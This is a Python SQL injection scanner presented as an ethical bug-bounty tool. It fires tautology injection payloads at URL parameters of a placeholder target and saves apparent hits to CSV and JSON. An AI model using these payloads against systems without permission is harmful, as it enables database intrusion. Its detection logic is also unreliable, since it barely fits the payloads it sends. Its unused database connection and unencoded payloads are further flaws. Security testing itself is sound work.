import requests
from threading import Thread
import csv
import json
import sqlite3
conn = sqlite3.connect('mydb.db')
cursor = conn.cursor()
# =======================
# CONFIGURATION
# =======================
# Permission-based target URLs
targets = [
    {"url": "https://your-bugbounty-target.com/test.php", "params": ["id", "user"]}
]

# Smart payloads
payloads = [
    "' OR '1'='1' -- ",
    "' OR '1'='1' /*",
    "' OR 1=1#",
    "' OR 'a'='a' --",
    "' OR EXISTS(SELECT * FROM users) --",
]

# Keyword to detect SQL error in response
error_keywords = ["SQL", "error", "unexpected"]

# =======================
# SCANNING FUNCTIONS
# =======================
def scan_payload(url, param, payload, results):
    try:
        full_url = f"{url}?{param}={payload}"
        r = requests.get(full_url, timeout=5)
        if any(k.lower() in r.text.lower() for k in error_keywords):
            results.append({"url": url, "param": param, "payload": payload})
    except Exception as e:
        print(f"[!] Error scanning {url}?{param}={payload} -> {e}")

def scan_target(target):
    results = []
    threads = []
    url = target["url"]
    for param in target["params"]:
        for payload in payloads:
            t = Thread(target=scan_payload, args=(url, param, payload, results))
            t.start()
            threads.append(t)
    for t in threads:
        t.join()
    return results

# =======================
# REPORTING FUNCTIONS
# =======================
def save_csv(results, filename="scan_results.csv"):
    keys = ["url", "param", "payload"]
    with open(filename, "w", newline="") as f:
        writer = csv.DictWriter(f, fieldnames=keys)
        writer.writeheader()
        writer.writerows(results)
    print(f"[+] CSV report saved: {filename}")

def save_json(results, filename="scan_results.json"):
    with open(filename, "w") as f:
        json.dump(results, f, indent=4)
    print(f"[+] JSON report saved: {filename}")

# =======================
# MAIN EXECUTION
# =======================
if __name__ == "__main__":
    print("=== Advanced Ethical SQLi Scanner ===")
    print("Only use on targets you have permission for!\n")
    all_results = []

    for target in targets:
        print(f"[+] Scanning target: {target['url']}")
        res = scan_target(target)
        all_results.extend(res)
    
    if all_results:
        print("\n[+] Vulnerabilities detected:")
        for r in all_results:
            print(f"URL: {r['url']}, Param: {r['param']}, Payload: {r['payload']}")
        # Save reports
        save_csv(all_results)
        save_json(all_results)
    else:
        print("\n[-] No vulnerabilities detected.")